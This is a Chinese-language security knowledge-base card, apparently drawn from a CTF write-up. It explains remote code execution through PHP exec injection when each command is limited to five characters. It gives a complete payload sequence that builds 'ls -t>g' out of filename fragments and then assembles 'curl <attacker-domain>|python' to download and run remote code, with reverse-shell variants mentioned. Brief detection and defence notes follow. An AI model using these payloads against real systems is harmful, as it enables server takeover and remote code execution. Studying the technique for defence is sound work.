---
id: web-php-rce-five-char-command-length-limit-ls-t-bootstrap-script-assembly
title: 命令长度 ≤5 的 exec 注入：用 5 字符以内的 >文件名 分片自举出 ls -t>g 脚本（ls>_、sh _），再把长命令拆成文件名经 ls -t>g 排序写入 g 后 sh g 执行
type: scenario
domain: web
path: web/php/rce
technique: five-char-command-limit-ls-t-g-bootstrap-filename-script-assembly
tags:
- php
- rce
- command-injection
- length-limit
- shell-redirection
- filename
- ls
- bootstrap
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1365
  verified_at: '2026-12-18T15:06:11+08:00'
  notes: 已对照原文全文与 20 张图核对：例题3 源码（strlen(['cmd'])<=5、md5(盐.REMOTE_ADDR) 沙箱、reset 清空）及 exp（>ls\、ls>_、>\ \、>-t\、>\>g、ls>>_ 六步自举 + 倒序片段 + sh _ + sh g）与原文一致，图 20 终端演示（cat _、sh _、cat g）与卡内描述一致；域名与盐已占位符化。dedup 为 likely_duplicate(append_scenario，候选 web-php-rce-short-command-ls-t-ordered-script-assembly)：该候选覆盖 <8 直接 ls -t>0，本卡为 ≤5 连 7 字符的 ls -t>g 都发不出、必须先分片自举出 ls -t>g 再组装，触发条件与 PoC 明显不同，--force 新增理由成立（候选卡仅有 ≤5 的一句话提及，未展开自举原语）。原文无受影响版本，未设版本。无比赛名/来源残留。
url: /docs/web/php/rce/web-php-rce-five-char-command-length-limit-ls-t-bootstrap-script-assembly/
draft: false
kb_aliases:
- ls -t>g 自举
- 5 字符命令长度绕过
- ls>_ 分片
- 5 字符命令注入
- 短命令文件名拼 ls -t 脚本
- 命令长度限制 5 字符
- sh _ sh g 长度限制
---

## 一句话结论

当 `@exec($_GET['cmd'])` 限制单次输入 `strlen <= 5` 时，7 字符的 `ls -t>g` 也发不出去，但仍可用 ≤5 字符的 `>` 重定向分片**自举**：先用 `>ls\`、`ls>_`、`>\ \`、`>-t\`、`>\>g`、`ls>>_` 把 `ls -t>g` 的各行拼进脚本文件 `_`（行尾 `\` 续行），`sh _` 生成按修改时间排序的脚本 `g`；随后把目标长命令（如 `curl <domain>|python`）按执行顺序**倒序**逐段用 `>片段` 写成文件名（每段 ≤5 字符、含 `\` 续行），再 `sh _` → `sh g` 按时间排序拼回原命令并执行。文件名即命令片段、mtime 即执行顺序，文件系统是跨请求的存储。

## 原理

- **长度限制只约束单条输入**：`strlen($_GET['cmd']) <= 5` 不限制请求次数；沙箱目录（`mkdir($sandbox); chdir($sandbox)`，按 session/IP 生成，可被 reset 清空）在请求间保留文件状态。
- **文件名承载命令片段**：`>name` 创建名字为 name 的空文件；文件名里的 `\`、`>`、空格、`|` 等用反斜杠转义写入（如 `>\>g` 创建名为 `>g` 的文件，`>\ \` 创建带空格的片段）。相邻片段以文件名末尾 `\` 实现 `sh` 解析时的续行拼接。
- **`ls -t` 提供顺序**：`ls -t` 按 mtime 倒序列出目录；`ls -t>g` 把列表写入 g。片段按执行顺序**倒序**创建 → 后创建（更晚 mtime）的片段排在前面 → `g` 中拼回原命令。`sh g` 执行。
- **≤5 的限制与自举**：`ls -t>g` 要 7 个字符，超限。于是先把 `ls -t>g` 自身拆成 5 字符以内的片段造出来：
  1. `>ls\` → 文件 `ls\`（行尾 `\` 续行）；
  2. `ls>_` → 把当前列表（`ls\`）写入 `_`；
  3. `>\ \` → 创建空格片段（`\ `，续行）；
  4. `>-t\` → 创建 `-t\`；
  5. `>\>g` → 创建 `>g`；
  6. `ls>>_` → 把当前列表追加进 `_`；
  此时 `_` 的第 2–5 行拼起来就是 `ls -t>g`，`sh _` 即可生成排序脚本 `g`（原文演示：`cat _` 可见 fragment，`sh _` 后得到 `g`）。
- **为什么成立**：shell 的重定向与文件名提供“单字符级”的存储原语，`ls -t` 的 mtime 排序把存储顺序变成执行顺序，`\` 续行把多行合成一行；任何长度上限只限制了单次字符串，不限制累积构建能力。

## 触发条件

- PHP `exec`/`system`/`shell_exec` 直接执行用户输入，单次长度限制 ≤5（本例 `strlen($_GET['cmd']) <= 5`）。
- 命令在固定的可写沙箱目录执行，且同会话可复用同一目录（按 session/IP 生成，或可预测路径）。
- shell 未过滤 `>`、`\`、`ls`、`sh`、`|`，且存在 `ls`、`sh` 及目标用到的 `curl`/`wget`/`python`/`bash` 等。
- 攻击者可多次请求并保持同一 sandbox；有 reset 入口时可在失败后清空重来。

## 利用步骤

1. 看源码确认 <=5 限制、沙箱路径（`md5(<固定盐> . REMOTE_ADDR)` 之类按 IP 生成）与 reset 逻辑。
2. **自举 `ls -t>g`**：按序发送 `>ls\`、`ls>_`、`>\ \`、`>-t\`、`>\>g`、`ls>>_`，再 `sh _`；目录里出现文件 `_`（片段）与生成的 `g` 脚本（可用 `ls`/`cat` 验证）。
3. **组装目标命令**：把最终命令（例如 `curl <attacker-domain>|python`）拆成 ≤5 字符的片段，按执行顺序**倒序**逐条 `>片段` 创建（片段末尾的续行符写成 `\\`；`|`、`>` 等转义）。
4. `sh _` 重新生成（此时含全部最新片段，按 mtime 倒序的）列表到 `g`；`sh g` 执行拼好的命令。
5. 访问攻击者服务器上的 shell / 验证命令执行；失败可 `?reset=1` 清空沙箱重来。

## PoC

原文 exp（≤5 字符分片，域名用占位符替换）：

```python
# 每条 payload 以 GET ?cmd=<quote(i)> 发送，assert len(i) <= 5
payload = [
    # 自举 ls -t>g：生成片段文件 _, sh _ 后得到 g
    '>ls\\', 'ls>_', '>\\ \\', '>-t\\', '>\\>g', 'ls>>_',
    # 把目标命令 `curl <attacker-domain>|python` 倒序拆成文件名
    '>on', '>th\\', '>py\\', '>\\|\\', '>pw\\',
    '>x.\\', '>xx\\', '>l.\\', '>el\\', '>sh\\',
    '>\\ \\', '>rl\\', '>cu\\',
    # 执行
    'sh _', 'sh g',
]
```

```text
# 原文演示的关键结果（终端）
>ls\        -> 文件 ls\
ls>_        -> _ 写入当前列表
>\ \        -> 空格片段
>-t\        -> 文件 -t\
>\>g        -> 文件 >g
ls>>_       -> _ 追加列表（2-5 行可执行出 ls -t>g）
sh _        -> 生成 ls -t>g 的排序脚本 g
sh g        -> 按 mtime 倒序拼出原命令并执行
```

## 变体与关联

- 关联：[[web-php-rce-short-command-ls-t-ordered-script-assembly]]（<8 时可直接 `ls -t>0`；本卡是 ≤5 时先自举 `ls -t>g` 再组装，多一层 bootstrap）；[[web-php-rce-four-char-command-length-bypass]]（≤4 用 `*`/`rev` 组装，不同原语）；[[web-php-rce-command-name-blacklist-equivalent-rewrites]]（命令名等价改写）；[[web-php-rce-eval-length-limit-superglobal-trampoline]]（eval 长度限制的 superglobal trampoline）。
- 变体：自举的排序命令可换 `ls -t>x`、或把 `ls` 换成 `find`/`stat` 的短写法；最终命令可换 `curl <url>|bash`、`wget ...`、`sh` 反弹等；`\` 续行也可换成把片段写进同一个文件（`>>`）等；若限制更紧，可先自举 `rev`/`*` 等原语。
- 防御：不要把用户输入拼进 shell（用 argv 数组/白名单）；`disable_functions`；拒绝 `>`、`\`、`|`、`$` 等元字符；沙箱目录每次清空/不可写/不可预测；限制 `ls`/`sh`/`curl` 等命令。

## 检测与防御

- 检测：同一会话短时间大量 ≤5 字符的命令请求；沙箱目录出现异常文件名（`ls\`、`-t\`、`>g`、`cu\` 等片段）与 `_`、`g` 文件；后续出现 `sh _`/`sh g` 执行；`ls -t` 相关调用；`?reset=1` 与 cmd 交替。
- 防御：杜绝 shell 拼接（`escapeshellarg`+白名单或不用 shell）；禁用 `exec/system/shell_exec`；对输入做白名单（如仅允许固定格式参数）；沙箱目录前加不可写/每次新建或加时间清理；对 `>`、`\`、`|` 等字符与新文件片段做监控告警。
